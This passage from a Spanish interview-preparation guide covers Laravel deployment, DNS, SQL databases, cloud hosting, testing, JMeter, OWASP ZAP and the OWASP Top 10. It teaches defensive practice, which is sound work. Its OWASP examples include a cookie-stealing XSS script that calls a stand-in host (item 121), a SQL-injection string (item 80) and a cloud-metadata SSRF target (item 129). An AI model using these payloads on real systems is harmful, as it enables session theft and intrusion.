🗣️ Cambiar la cerradura con clave de la puerta principal por una llave física única.
🔧 Llaves: `ssh-keygen -t ed25519` + `ssh-copy-id`. En `/etc/ssh/sshd_config`: `PasswordAuthentication no`, `PermitRootLogin no`. Instalar `fail2ban`, limitar usuarios (`AllowUsers`). Recargar con `systemctl reload ssh` **sin cerrar tu sesión actual** hasta verificar que entras.
💡 Un servidor expuesto recibe intentos de fuerza bruta en minutos; revisa `/var/log/auth.log`.

**60. ¿Qué es cron y cómo corres el scheduler de Laravel?**
🗣️ Es el despertador del servidor: ejecuta tareas a horas definidas.
🔧 Sintaxis `min hora día mes díaSemana comando`. Laravel necesita solo una entrada y él decide qué ejecutar:
💡
```bash
* * * * * cd /var/www/app && php artisan schedule:run >> /dev/null 2>&1
```
Si olvidas esta línea, ninguna tarea programada corre (reportes, limpiezas).

**61. ¿Qué es Supervisor?**
🗣️ El supervisor de turno que, si un empleado se cae, lo levanta de nuevo.
🔧 Mantiene procesos persistentes (`queue:work`) y los reinicia al fallar. Config en `/etc/supervisor/conf.d/*.conf`; `supervisorctl reread && update`. Tras desplegar, `php artisan queue:restart` para que tomen el código nuevo.
💡 Sin Supervisor, el worker muere por un error de memoria y la cola se acumula sin que nadie lo note.

**62. ¿Cómo transfieres archivos y despliegas?**
🗣️ Es "mudar" tu código al servidor: a mano (con riesgo) o con un robot que siempre lo hace igual.
🔧 `scp`, `rsync -avz --exclude .env`, `git pull`. Mejor: pipeline que ejecuta `composer install --no-dev`, `migrate --force`, cachés y recarga. Idealmente despliegue sin downtime (carpetas `releases/` + symlink `current`).
💡 Entregar por FTP "arrastrando archivos" es la causa común de "en mi máquina funciona".

---

## 5. Dominios y DNS

**63. ¿Qué es DNS?**
🗣️ Es la "agenda telefónica de internet": tú recuerdas `ejemplo.cl` y DNS dice en qué dirección (IP) está.
🔧 Sistema jerárquico: raíz → TLD (`.cl`) → dominio → subdominio. Un resolutor consulta, y cachea según el TTL.
💡 Escribir `ejemplo.cl` dispara: navegador → resolutor del ISP → servidores autoritativos → IP → conexión.

**64. ¿Qué tipos de registros DNS conoces?**
🗣️ Son las distintas "líneas" de la agenda: dirección de la casa (A), apodos (CNAME), buzón de correo (MX).
🔧 A (IPv4), AAAA (IPv6), CNAME (alias), MX (correo), TXT (SPF/DKIM/verificaciones), NS (servidores de nombres), SOA, CAA.
💡 Correos que caen en spam: faltan registros SPF/DKIM/DMARC en TXT.

**65. ¿Diferencia entre A y CNAME?**
🗣️ A = dirección exacta; CNAME = "yo soy otro nombre de aquel".
🔧 A apunta a una IP; CNAME apunta a otro nombre (`www → ejemplo.cl`). No se puede poner CNAME en el apex (`ejemplo.cl`) junto con otros registros (MX, NS).
💡 `app.ejemplo.cl CNAME miapp.azurewebsites.net`: si Azure cambia la IP, no tocas nada.

**66. ¿Qué es TTL y por qué importa en una migración?**
🗣️ Es la "fecha de caducidad" de la dirección guardada en la agenda de cada resolutor.
🔧 Segundos que se cachea un registro. Antes de migrar, baja el TTL (300 s) 24-48 h antes; luego cambia la IP; después puedes subirlo.
💡 Con TTL 86400 (24 h), parte de los usuarios iría al servidor viejo todo el día.

**67. ¿Cómo apuntas un dominio a un servidor nuevo?**
🗣️ Actualizar la dirección en la agenda y preparar la casa para recibir visitas con ese nombre.
🔧 1) Registro A para `@` y `www` hacia la IP pública de la VM; 2) esperar propagación; 3) `server_name` en Nginx/Apache; 4) certificado TLS; 5) verificar con `dig`/`curl`.
💡 Para probar antes del cambio DNS: `curl -H "Host: ejemplo.cl" http://IP/`.

**68. ¿Cómo verificas DNS desde la terminal?**
🗣️ Es preguntarle directamente a la agenda qué dice.
🔧 `dig ejemplo.cl A`, `dig +short MX ejemplo.cl`, `nslookup ejemplo.cl`, `dig @8.8.8.8 ejemplo.cl` (consultar un resolutor concreto), `dig +trace`.
💡 Comparar tu resolutor local vs `@8.8.8.8` revela si es un problema de caché/propagación.

**69. El sitio funciona por IP pero no por dominio. ¿Qué revisas?**
🗣️ Si llegas con la dirección pero no con el nombre, la agenda está mal o desactualizada.
🔧 Registro DNS incorrecto o sin propagar; caché local (`ipconfig /flushdns`, `resolvectl flush-caches`); `server_name` mal escrito (cae en el vhost por defecto); firewall; dominio vencido.
💡 Un dominio recién registrado puede tardar horas; un dominio vencido muestra la página del registrador.

**70. ¿Para qué sirve el archivo hosts?**
🗣️ Es tu agenda personal: si anotas ahí un nombre, tu computador la consulta antes que la agenda pública.
🔧 `/etc/hosts` o `C:\Windows\System32\drivers\etc\hosts`. Se usa para dominios locales (`127.0.0.1 miapp.test`) y para probar migraciones antes de cambiar DNS. Requiere permisos de administrador.
💡 Olvidar una entrada vieja en hosts es una causa clásica de "a mí me abre el sitio antiguo".

---

## 6. Bases de datos MySQL / PostgreSQL

**71. ¿Diferencias entre INNER, LEFT, RIGHT JOIN?**
🗣️ Clientes y pedidos: INNER = solo clientes *que tienen* pedidos; LEFT = todos los clientes, tengan o no pedidos.
🔧 INNER: coincidencias; LEFT: todo lo de la izquierda + coincidencias (NULL si no hay); RIGHT: inverso; FULL OUTER: todo de ambos lados (Postgres).
💡
```sql
SELECT c.nombre, COUNT(p.id) AS pedidos
FROM clientes c LEFT JOIN pedidos p ON p.cliente_id = c.id
GROUP BY c.id, c.nombre;       -- incluye clientes con 0 pedidos
```

**72. ¿Qué son clave primaria y foránea?**
🗣️ PK = RUT: único por persona. FK = poner el RUT del cliente en cada factura para saber de quién es.
🔧 PK identifica cada fila; FK referencia la PK de otra tabla y garantiza integridad (`ON DELETE RESTRICT|CASCADE|SET NULL`).
💡 Sin FK puedes borrar un cliente y dejar "pedidos huérfanos".

**73. ¿Qué es un índice y cuándo perjudica?**
🗣️ Es el índice de un libro: buscas el tema y vas directo a la página, en vez de leerlo entero. Pero mantenerlo cuesta cada vez que se agrega una página.
🔧 Estructura (normalmente B-tree) que acelera lecturas por `WHERE/JOIN/ORDER BY`; ralentiza INSERT/UPDATE y ocupa espacio. Evitar columnas de baja cardinalidad (ej. booleano). Índices compuestos: el orden de columnas importa.
💡 `CREATE INDEX idx_pedidos_cliente_fecha ON pedidos (cliente_id, fecha);` Una consulta de 8 s pasa a milisegundos.

**74. ¿Cómo analizas una consulta lenta?**
🗣️ Pides al "GPS" de la base de datos la ruta que planea seguir y buscas desvíos tontos.
🔧 `EXPLAIN` (plan) y `EXPLAIN ANALYZE` (ejecuta y mide, Postgres). Buscar `Seq Scan`/full table scan en tablas grandes, joins sin índice, `filesort`. Habilitar slow query log (MySQL) o `pg_stat_statements`.
💡 Un `WHERE LOWER(email) = ...` no usa el índice normal de `email`: se arregla con índice funcional.

**75. ¿Qué son transacciones y ACID?**
🗣️ Una transferencia bancaria: descontar de A y abonar a B es "todo o nada".
🔧 Atomicidad, Consistencia, Aislamiento, Durabilidad. En Laravel `DB::transaction(fn () => ...)`: si algo lanza excepción, hace *rollback*.
💡
```php
DB::transaction(function () use ($a, $b, $monto) {
    $a->decrement('saldo', $monto);
    $b->increment('saldo', $monto);
});
```

**76. ¿Qué son los niveles de aislamiento?**
🗣️ Cuánto "ve" una persona de lo que otra está editando a la vez en un mismo documento compartido.
🔧 Read Uncommitted, Read Committed (por defecto en Postgres), Repeatable Read (MySQL/InnoDB), Serializable. Más aislamiento = más seguridad, menos concurrencia. Problemas: dirty read, non-repeatable read, phantom read, deadlocks.
💡 Dos compras simultáneas del último producto: se resuelve con `lockForUpdate()` o restricciones.

**77. ¿Diferencia entre `GROUP BY` y `HAVING`?**
🗣️ `WHERE` filtra personas antes de formar los grupos; `HAVING` filtra los grupos ya formados.
🔧 `WHERE` actúa antes de agregar; `HAVING` después de `COUNT/SUM`.
💡 `SELECT cliente_id, COUNT(*) FROM pedidos WHERE estado='pagado' GROUP BY cliente_id HAVING COUNT(*) > 5;`

**78. ¿Diferencia entre `DELETE`, `TRUNCATE` y `DROP`?**
🗣️ DELETE = sacar hojas de un cuaderno; TRUNCATE = arrancar todas y dejar el cuaderno vacío; DROP = tirar el cuaderno.
🔧 DELETE con WHERE, transaccional, dispara triggers. TRUNCATE vacío rápido, reinicia contadores (en MySQL hace commit implícito). DROP elimina la tabla.
💡 Siempre `SELECT` con el mismo `WHERE` antes de un `DELETE`, y trabajar dentro de una transacción.

**79. ¿Qué es la normalización?**
🗣️ No escribir la dirección del cliente en cada factura; guardarla una vez y referenciarla.
🔧 1FN (valores atómicos), 2FN (sin dependencias parciales), 3FN (sin dependencias transitivas). Reduce redundancia y anomalías de actualización; a veces se desnormaliza por rendimiento (reportes).
💡 Cambiar el teléfono de un cliente en 1 lugar vs. en 500 facturas.

**80. ¿Cómo previenes SQL Injection?**
🗣️ Que los datos del usuario nunca puedan "disfrazarse" de instrucciones.
🔧 Consultas parametrizadas (PDO, Query Builder, Eloquent); nunca concatenar; en `DB::raw()` usar bindings; usuario de BD con mínimos privilegios; validar entradas.
💡
```php
DB::select('select * from users where email = ?', [$email]);  // seguro
// "' OR 1=1 --" ingresado en un login  → rompe consultas concatenadas
```

**81. ¿Diferencias principales entre MySQL y PostgreSQL?**
🗣️ MySQL = el auto popular, simple y rápido. PostgreSQL = el auto "todo terreno", más estricto y con más funciones avanzadas.
🔧 Postgres: más fiel al estándar SQL, JSONB, arrays, UUID, CTEs, window functions, `RETURNING`, extensiones (PostGIS), DDL transaccional. MySQL: `AUTO_INCREMENT`, muy extendido en hosting. En Postgres los identificadores entre comillas son case-sensitive y `GROUP BY` es más estricto.
💡 Migrar de MySQL a Postgres: cuidado con comparaciones de texto (case-sensitive), `LIMIT x,y`, tipos y `AUTO_INCREMENT → IDENTITY`.

**82. ¿Cómo haces respaldo y restauración?**
🗣️ Una copia de seguridad *que no se ha probado restaurar* es solo una esperanza.
🔧 MySQL: `mysqldump -u user -p db > backup.sql` / `mysql db < backup.sql`. Postgres: `pg_dump -Fc db > backup.dump` / `pg_restore -d db backup.dump`. Automatizar por cron, guardar fuera del servidor, probar restauración periódicamente.
💡 Cron diario 02:00 → dump comprimido → subir a almacenamiento externo → retener 30 días.

**83. ¿Cómo creas usuario y BD en PostgreSQL?**
🗣️ Creas la "bodega" y le entregas la llave solo a quien corresponde.
🔧
```sql
CREATE USER app WITH PASSWORD 'secreta';
CREATE DATABASE appdb OWNER app;
GRANT ALL PRIVILEGES ON DATABASE appdb TO app;
```
Acceso remoto: `listen_addresses` en `postgresql.conf` y regla en `pg_hba.conf`. Mejor mantenerlo en localhost/red privada.
💡 Error "FATAL: no pg_hba.conf entry for host" = falta esa regla.

**84. ¿Y en MySQL?**
🗣️ Lo mismo: crear la bodega y dar la llave.
🔧
```sql
CREATE DATABASE appdb CHARACTER SET utf8mb4 COLLATE utf8mb4_unicode_ci;
CREATE USER 'app'@'localhost' IDENTIFIED BY 'secreta';
GRANT ALL ON appdb.* TO 'app'@'localhost';
FLUSH PRIVILEGES;
```
Usa `utf8mb4` para soportar emojis y todos los caracteres.
💡 `'app'@'localhost'` ≠ `'app'@'%'`: el host forma parte de la identidad.

**85. ¿Qué es una CTE y una window function?**
🗣️ CTE: una "nota auxiliar" con nombre para ordenar un cálculo largo. Window function: ranking sin perder el detalle de cada fila.
🔧 `WITH ... AS (...)`; `ROW_NUMBER()`, `RANK()`, `SUM() OVER (...)`.
💡
```sql
SELECT cliente_id, fecha, total,
       ROW_NUMBER() OVER (PARTITION BY cliente_id ORDER BY fecha DESC) AS rn
FROM pedidos;       -- rn = 1 es el último pedido de cada cliente
```

**86. ¿Qué es JSONB en Postgres?**
🗣️ Un cajón para datos "variables" sin tener que crear una columna para cada cosa.
🔧 JSON binario indexable (GIN). Consultas: `data->>'nombre'`, `@>`. Ideal para atributos flexibles; no reemplaza el modelado relacional.
💡 `SELECT * FROM productos WHERE atributos @> '{"color":"rojo"}';`

**87. ¿Qué son vistas, procedimientos almacenados y triggers?**
🗣️ Vista: un "filtro guardado"; procedimiento: una "receta" en la BD; trigger: una "alarma" que reacciona a un cambio.
🔧 Útiles pero con moderación: la lógica de negocio escondida en triggers es difícil de versionar, probar y depurar.
💡 Auditoría automática (quién cambió qué) es un caso legítimo para triggers.

**88. ¿Cómo manejas paginación eficiente?**
🗣️ `OFFSET` grande es como contar 100.000 páginas para llegar a la 100.001; el cursor es poner un marcador.
🔧 `LIMIT/OFFSET` es simple pero lento con offsets altos. Keyset: `WHERE id > :ultimo ORDER BY id LIMIT 20`. Laravel: `paginate()` y `cursorPaginate()`.
💡 En una tabla de 5 millones, la página 20.000 con OFFSET puede tardar segundos; con keyset, milisegundos.

---

## 7. Cloud: Azure / Linode / VM

**89. ¿Qué es IaaS, PaaS y SaaS?**
🗣️ IaaS = alquilas un terreno vacío y construyes; PaaS = alquilas una oficina equipada, solo traes tu trabajo; SaaS = usas un servicio listo (como un hotel).
🔧 IaaS: VM (Azure VM, Linode) — tú administras SO y parches. PaaS: Azure App Service — la plataforma gestiona SO y escalado. SaaS: Microsoft 365.
💡 IaaS da control total pero más mantenimiento; PaaS, menos trabajo operativo pero menos flexibilidad.

**90. ¿Dónde alojarías una app Laravel en Azure?**
🗣️ Depende de si quieres "casa propia" (VM, control) o "departamento con conserje" (App Service, menos trabajo).
🔧 (a) App Service (PHP) + Azure Database for PostgreSQL: simple, escalado y SSL integrados. (b) VM Linux con Nginx + PHP-FPM: control total, costo menor. (c) Contenedores (Container Apps/AKS). Elegir según equipo, presupuesto y control.
💡 Para un equipo pequeño sin sysadmin: App Service + BD gestionada con backups automáticos.

**91. Pasos para publicar en una VM Linux (Azure o Linode).**
🗣️ Armar y abrir una tienda: local, servicios básicos, mercadería, letrero y permisos.
🔧 1) Crear VM + llave SSH; 2) abrir 22/80/443 (NSG/Cloud Firewall); 3) instalar Nginx, PHP-FPM, Composer; 4) BD; 5) clonar repo; 6) `.env`; 7) `composer install --no-dev -o`; 8) `php artisan key:generate`, `migrate --force`; 9) permisos; 10) vhost; 11) DNS; 12) certbot; 13) cron/Supervisor; 14) backups.
💡 Verificar al final: `curl -I https://ejemplo.cl` → 200 y `APP_DEBUG=false`.

**92. ¿Qué es un NSG en Azure?**
🗣️ El guardia de la entrada de la red de la VM, con una lista de quién puede pasar y por qué puerta.
🔧 Network Security Group: reglas entrada/salida por puerto, protocolo, IP, con prioridad. Aunque UFW permita el 443, si el NSG lo bloquea no responde.
💡 "Funciona dentro de la VM pero no desde fuera" → revisar NSG antes de tocar Nginx.

**93. ¿Cómo gestionas secretos?**
🗣️ Las contraseñas son las llaves maestras: no se guardan en un cuaderno público.
🔧 Nunca en Git. `.env` con permisos restringidos (600), Azure Key Vault, GitHub Secrets en CI. Rotar si se filtran. `.env` en `.gitignore`.
💡 Si subiste una clave a GitHub, borrarla del último commit **no basta**: queda en el historial; hay que rotarla.

**94. ¿Qué estrategia de backup propones?**
🗣️ Tener copias en distintos lugares: si se incendia la oficina, la copia no está dentro.
🔧 3-2-1: 3 copias, 2 medios, 1 fuera del sitio. Snapshot de VM + dump programado de BD + archivos subidos. Definir RPO/RTO y probar la restauración.
💡 Dump nocturno + snapshot semanal + copia a otro proveedor/región.

**95. ¿Cómo escalarías una aplicación con más tráfico?**
🗣️ Un restaurante lleno: más grande (vertical) o más sucursales con un recepcionista que reparte clientes (horizontal).
🔧 Vertical: más CPU/RAM. Horizontal: varias instancias tras balanceador; sesiones y caché en Redis (no en archivo local); BD gestionada o réplicas de lectura; CDN; colas. Primero medir el cuello de botella (JMeter, métricas).
💡 Con sesiones en archivo local, el usuario "se desloguea" al caer en otra instancia.

**96. ¿Qué es un balanceador de carga?**
🗣️ El que reparte a los clientes entre las cajas disponibles de un supermercado.
🔧 Distribuye tráfico, hace health checks y retira instancias caídas. Azure Load Balancer/App Gateway, Linode NodeBalancer, Nginx `upstream`.
💡 Permite desplegar sin downtime: sacas una instancia, actualizas, la devuelves.

**97. ¿Qué es Docker y para qué lo usarías en PHP?**
🗣️ Una "lonchera" sellada con la app y todo lo que necesita: funciona igual en cualquier lugar.
🔧 Contenedores reproducibles (dev = staging = prod). `docker-compose` con nginx, php-fpm, postgres y redis. Evita el "en mi máquina funciona" y facilita onboarding.
💡 `docker compose up -d` levanta todo el entorno de un nuevo dev en minutos.

**98. ¿Cómo monitorizas una app en producción?**
🗣️ Tablero de instrumentos + alarmas: te enteras del problema antes que el cliente.
🔧 Logs centralizados, métricas de CPU/RAM/disco (Azure Monitor, Netdata), uptime checks, alertas, errores con Sentry/Telescope, `/health` endpoint.
💡 Alerta cuando el disco supere 80 %: evita caídas por "No space left on device".

---

## 8. Testing a nivel código

**99. ¿Qué es la pirámide de testing?**
🗣️ Un edificio: muchos cimientos pequeños y baratos (tests unitarios) y pocos pisos altos, caros y frágiles (E2E).
🔧 Base: muchas pruebas unitarias (rápidas, aisladas). Medio: integración/API. Punta: pocas E2E por UI (lentas, sensibles a cambios). Una pirámide invertida ("cono de helado") hace las suites lentas y poco confiables.
💡 1000 unitarias en 30 s, 100 de API en 2 min, 15 E2E de flujos críticos (login, compra).

**100. ¿Diferencia entre prueba unitaria, de integración y E2E?**
🗣️ Unitaria: probar una rueda sola. Integración: probar que rueda y eje encajan. E2E: manejar el auto completo.
🔧 Unitaria: una clase/función aislada. Integración: varios componentes reales (controlador + BD). E2E: flujo completo desde la UI con Cypress/Playwright.
💡 Unitaria: `calcularIva()`. Integración: `POST /pedidos` guarda en BD. E2E: el usuario inicia sesión, agrega al carrito y paga.

**101. ¿Cómo estructuras una prueba con PHPUnit?**
🗣️ Preparar el escenario, hacer la acción, comprobar el resultado.
🔧 Patrón Arrange-Act-Assert; nombres descriptivos; una idea por test; independientes entre sí.
💡
```php
public function test_aplica_descuento_a_clientes_vip(): void
{
    $calc = new CalculadoraPrecio();                 // Arrange
    $total = $calc->total(10000, esVip: true);       // Act
    $this->assertSame(9000, $total);                 // Assert
}
```

**102. ¿Qué son mock, stub y fake?**
🗣️ En un simulacro de incendio no quemas el edificio: usas humo falso. Los dobles de prueba reemplazan lo real (pasarela de pago, correo) para probar sin consecuencias.
🔧 Stub: devuelve respuestas fijas. Mock: además verifica que se llamó como se esperaba. Fake: implementación simple funcional (BD en memoria). Laravel: `Http::fake()`, `Mail::fake()`, `Queue::fake()`, Mockery.
💡
```php
Http::fake(['api.sii.cl/*' => Http::response(['ok' => true], 200)]);
```
Así tus tests no dependen de internet ni cobran de verdad.

**103. ¿Cómo pruebas una API en Laravel?**
🗣️ Haces de "cliente" automático: envías la petición y verificas respuesta y efectos.
🔧 Feature tests con `RefreshDatabase` y factories; verifican estado HTTP, estructura JSON y datos en BD. Probar camino feliz *y* errores (validación 422, sin permiso 403, no autenticado 401).
💡
```php
$this->actingAs($user)->postJson('/api/pedidos', $data)
     ->assertCreated()->assertJsonPath('data.estado', 'pendiente');
$this->assertDatabaseHas('pedidos', ['cliente_id' => $user->id]);
```

**104. ¿Qué es TDD?**
🗣️ Primero escribes el examen y luego estudias para aprobarlo.
🔧 Ciclo Red → Green → Refactor. Ventajas: diseño más simple y red de seguridad. No siempre es práctico; sí muy útil en lógica compleja y para reproducir un bug con un test antes de corregirlo.
💡 Llega un bug: escribes un test que lo reproduce (falla), lo arreglas (pasa) y queda protegido contra regresión.

**105. ¿Qué es cobertura de código y es suficiente?**
🗣️ Medir cuántas habitaciones de la casa revisó el inspector, no si las revisó *bien*.
🔧 Porcentaje de líneas/ramas ejecutadas durante los tests (Xdebug/PCOV). 100 % no garantiza calidad: pueden faltar aserciones o casos límite. Meta razonable: alta en lógica de negocio crítica.
💡 Un test que ejecuta código sin `assert` sube la cobertura pero no protege de nada.

**106. ¿Qué herramientas de calidad estática conoces?**
🗣️ Un corrector ortográfico para código: detecta errores sin ejecutarlo.
🔧 PHPStan/Larastan (tipos), PHP_CodeSniffer/Pint (estilo), SonarQube (calidad y seguridad), ESLint/Prettier (JS). Se integran al CI para bloquear PRs con problemas.
💡 PHPStan detecta llamar a un método inexistente antes de que lo descubra el usuario.

**107. ¿Qué es una prueba de regresión y un smoke test?**
🗣️ Regresión: tras reparar la cocina, verificar que no se rompió el baño. Smoke: encender el aparato y ver que no sale humo.
🔧 Regresión: la suite verifica que lo ya funcionaba sigue funcionando. Smoke: pocas pruebas rápidas de lo crítico tras cada despliegue (¿carga el login? ¿responde `/health`?). Otros: *sanity*, aceptación (UAT).
💡 Después de desplegar: smoke de login + listar + crear. Si falla, rollback.

**108. ¿Cómo documentas un caso de prueba o un bug?**
🗣️ Que otra persona, sin hablar contigo, pueda reproducir lo mismo.
🔧 Caso de prueba: ID, precondiciones, pasos, datos, resultado esperado, resultado obtenido, evidencia. Bug: título claro, entorno/versión, pasos para reproducir, esperado vs actual, severidad/prioridad, capturas/logs. Herramientas: Jira, Azure DevOps, GitHub Issues.
💡 Mal: "el login no funciona". Bien: "Login con usuario con tilde (José) devuelve 500 en staging v1.4.2; esperado: sesión iniciada; log adjunto".

---

## 9. Pruebas de carga (JMeter) y seguridad (OWASP ZAP)

**109. ¿Diferencia entre prueba de carga, estrés, soak y spike?**
🗣️ Carga: ¿aguanta un día normal de ventas? Estrés: ¿aguanta una liquidación y dónde se rompe? Soak: ¿aguanta trabajar horas sin cansarse? Spike: ¿aguanta una avalancha repentina?
🔧 Carga: tráfico esperado. Estrés: más allá del límite para ver el punto de quiebre. Soak/resistencia: carga sostenida por horas (fugas de memoria). Spike: salto brusco de usuarios.
💡 E-commerce: carga (500 usuarios), spike (campaña con 3000 en 1 minuto), soak (8 h).

**110. ¿Qué es JMeter y sus componentes?**
🗣️ Un "simulador de multitud" que genera muchos usuarios falsos para ver si el sitio se aguanta.
🔧 Test Plan → Thread Group (usuarios, ramp-up, loops) → Samplers (HTTP Request) → Config Elements (HTTP Defaults, CSV Data Set, Cookie Manager) → Assertions → Timers (think time) → Listeners.
💡 Escenario: login → listar → crear pedido → logout, con 100 usuarios.

**111. ¿Qué son threads, ramp-up y loop count?**
🗣️ Threads: cuántas personas. Ramp-up: en cuánto tiempo entran. Loop: cuántas veces repiten.
🔧 100 threads con ramp-up 50 s = 2 usuarios nuevos/segundo. Un ramp-up de 0 equivale a un spike.
💡 Sin ramp-up gradual obtienes un pico irreal que tumba el servidor por razones que no reflejan el uso real.

**112. ¿Qué métricas analizas?**
🗣️ Cuántos clientes atiendes por minuto, cuánto esperan y a cuántos les fue mal.
🔧 Throughput (req/s), tiempo de respuesta promedio y percentiles (p90/p95/p99), error rate, latencia, y CPU/RAM/BD del servidor. El promedio engaña: p95 = "el 95 % de los usuarios esperó menos que esto".
💡 Promedio 300 ms pero p99 de 8 s: 1 de cada 100 usuarios tiene una experiencia pésima.

**113. ¿Cómo ejecutas JMeter correctamente?**
🗣️ Diseñas con la herramienta visual, pero la prueba real se ejecuta "sin pantalla" para no gastar recursos.
🔧 Diseñar en GUI; ejecutar en CLI: `jmeter -n -t plan.jmx -l resultados.jtl -e -o reporte/` (genera dashboard HTML). Ejecutar desde una máquina distinta del servidor probado; apagar listeners pesados.
💡 La GUI consume mucho y distorsiona resultados con muchos usuarios.

**114. ¿Cómo manejas login y tokens dinámicos?**
🗣️ Si el sitio da un "pase de un solo uso" en cada visita, debes capturarlo y presentarlo en el siguiente paso.
🔧 Cookie Manager (sesión); extractores (Regular Expression, CSS/JSON Extractor) para capturar `_token` CSRF y reutilizarlo como `${token}`; CSV Data Set Config para múltiples usuarios.
💡 Sin extraer el CSRF, todas las peticiones devuelven 419 y la prueba es inútil: ¡siempre verifica con Assertions!

**115. ¿Qué cuellos de botella aparecen en una app PHP bajo carga?**
🗣️ Es el embudo de la botella: da igual lo ancha que sea el resto si el cuello es angosto.
🔧 `pm.max_children` agotado; consultas sin índice; conexiones máximas de BD; sin OPcache/caché; I/O de disco; sesiones en archivo que bloquean; llamadas externas lentas. Soluciones: tuning FPM, índices, Redis, colas, caché, más instancias.
💡 JMeter muestra tiempos que suben + `htop` con CPU al 100 % en MySQL → el problema es la BD, no PHP.

**116. ¿Qué es OWASP ZAP y cómo lo usas?**
🗣️ Un "inspector de seguridad automático" que prueba puertas y ventanas del sitio para ver si alguna está mal cerrada.
🔧 Proxy de seguridad gratuito. Modos: Spider/AJAX Spider (descubre páginas), Passive Scan (analiza tráfico sin atacar), Active Scan (ataca para detectar vulnerabilidades). Flujo: definir contexto/alcance → autenticar → spider → active scan → revisar alertas.
💡 Solo contra entornos de prueba y con autorización; un active scan puede crear/modificar datos.

**117. ¿Cómo generas un reporte ZAP?**
🗣️ El informe del inspector: qué encontró, qué tan grave es y cómo arreglarlo.
🔧 `Report → Generate Report` (HTML/PDF/JSON/XML). Incluye alertas por riesgo (High/Medium/Low/Informational), URL, evidencia, solución y referencias CWE/OWASP. Hay que hacer triage de falsos positivos.
💡 Hallazgo típico: "Missing Anti-clickjacking Header" → solución: `X-Frame-Options` o CSP `frame-ancestors`.

**118. ¿Cómo integras ZAP en CI?**
🗣️ Que el inspector revise automáticamente cada vez que se entrega una versión.
🔧 `docker run -t ghcr.io/zaproxy/zaproxy:stable zap-baseline.py -t https://staging.ejemplo.cl -r reporte.html`. Baseline = pasivo y rápido; full = activo y lento. Publicar el reporte como artefacto.
💡 Nunca escanear producción ni sistemas de terceros sin autorización.

---

## 10. OWASP Top 10 aplicado a PHP (2021)

**119. A01 Broken Access Control.**
🗣️ En un hotel, tu tarjeta abre tu habitación, pero si también abre la del lado hay un problema.
🔧 Usuarios actuando fuera de sus permisos; ejemplo IDOR: cambiar `/pedidos/5` por `/pedidos/6`. Mitigar: autorizar siempre en el servidor (Policies/Gates), denegar por defecto, no confiar en que "el botón está oculto".
💡
```php
public function show(Pedido $pedido) {
    $this->authorize('view', $pedido);   // la Policy valida que sea suyo
    return new PedidoResource($pedido);
}
```

**120. A02 Cryptographic Failures.**
🗣️ Enviar datos sensibles en una postal en vez de en sobre sellado, o guardar las claves a la vista.
🔧 HTTPS siempre; contraseñas con `password_hash()`/`Hash::make()` (bcrypt/argon2), nunca MD5/SHA1; cifrar datos sensibles (`Crypt`); no loguear secretos.
💡 Si se filtra la BD con contraseñas en MD5, se rompen en minutos; con bcrypt cuesta muchísimo más.

**121. A03 Injection (SQLi, comandos, XSS).**
🗣️ Que un dato ingresado por el usuario sea interpretado como una orden.
🔧 SQLi: consultas preparadas. Comandos: evitar `exec/system` con input; `escapeshellarg`. XSS: escapar salida (`htmlspecialchars`; Blade `{{ }}` escapa, `{!! !!}` no).
💡
```php
echo htmlspecialchars($comentario, ENT_QUOTES, 'UTF-8');
// Peligro: <script>fetch('//malo.com?c='+document.cookie)</script>
```

**122. ¿Qué es XSS y sus tipos?**
🗣️ Alguien deja una nota trampa en el tablón de la empresa y cualquiera que la lea ejecuta lo que dice.
🔧 Inyección de JS en la página. Reflejado (en la URL), almacenado (guardado en BD, p. ej. comentarios) y DOM-based. Mitigar: escape según contexto, CSP, cookies `HttpOnly`, evitar `innerHTML`/`v-html` con datos no confiables.
💡 Un comentario con `<script>` en un foro roba la sesión de todos los que lo ven.

**123. A04 Insecure Design.**
🗣️ Un edificio mal diseñado no se arregla con mejores candados.
🔧 Fallas de diseño, no de código: sin límites de uso, flujos que se pueden saltar. Mitigar con modelado de amenazas, mínimo privilegio y requisitos de seguridad desde el inicio.
💡 Una recuperación de contraseña con pregunta secreta adivinable, o sin límite de intentos.

**124. A05 Security Misconfiguration.**
🗣️ Instalar una caja fuerte y dejarla con la clave de fábrica o abierta.
🔧 `APP_DEBUG=true` en producción, `display_errors=On`, directory listing, credenciales por defecto, `phpinfo()` expuesto, `.env` accesible. Mitigar: hardening de Nginx/Apache, `expose_php=Off`, docroot en `public/`, cabeceras de seguridad.
💡 Un error de Laravel con debug activo muestra variables del `.env`: claves de BD a la vista.

**125. A06 Vulnerable and Outdated Components.**
🗣️ Usar piezas con defectos de fábrica ya conocidos por todos.
🔧 Dependencias con CVEs. Usar `composer audit`, `npm audit`, Dependabot, actualizar PHP/Laravel/paquetes; eliminar los que no se usan.
💡 PHP 7.4 ya no recibe parches de seguridad.

**126. A07 Identification and Authentication Failures.**
🗣️ Una puerta de entrada que permite probar claves infinitas sin que nadie se entere.
🔧 Contraseñas débiles, fuerza bruta, sesiones no rotadas. Mitigar: rate limiting (`throttle`), MFA, `session_regenerate_id`, política de contraseñas, mensajes genéricos ("credenciales inválidas").
💡 `RateLimiter` limita a 5 intentos por minuto por IP + usuario.

**127. A08 Software and Data Integrity Failures.**
🗣️ Aceptar un paquete sin verificar quién lo envió ni si fue alterado.
🔧 Deserialización insegura (`unserialize()` con datos del usuario puede ejecutar código), dependencias/CI sin verificar. Usar JSON, firmar datos, mantener `composer.lock`, proteger pipelines.
💡 Cookie serializada y manipulable por el usuario → ejecución remota. Usar `json_decode` y firma.

**128. A09 Security Logging and Monitoring Failures.**
🗣️ Una tienda sin cámaras: si roban, no te enteras ni sabes cómo.
🔧 Registrar logins fallidos, accesos denegados y cambios sensibles (sin datos personales/contraseñas), con alertas y retención.
💡 Detectar 500 intentos de login desde una IP en 2 minutos y alertar.

**129. A10 SSRF.**
🗣️ Engañar a un empleado interno para que vaya a buscar algo a una oficina restringida en tu nombre.
🔧 El servidor hace peticiones a una URL controlada por el atacante (p. ej. metadatos cloud `169.254.169.254`). Mitigar: lista blanca de hosts, bloquear IPs internas, validar redirecciones.
💡 Un "importar imagen desde URL" que acepta `http://169.254.169.254/...` puede filtrar credenciales de la VM.

**130. ¿Qué es CSRF y cómo lo previene Laravel?**
🗣️ Un impostor te hace firmar un documento sin que lo notes, aprovechando que ya estás dentro de la oficina.
🔧 Fuerza a un usuario autenticado a ejecutar acciones no deseadas desde otro sitio. Laravel: token `@csrf` (middleware `VerifyCsrfToken`) y cookies `SameSite`. APIs con token Bearer no son vulnerables de la misma forma.
💡 `419 Page Expired` en un formulario suele ser un token CSRF ausente o expirado.

---

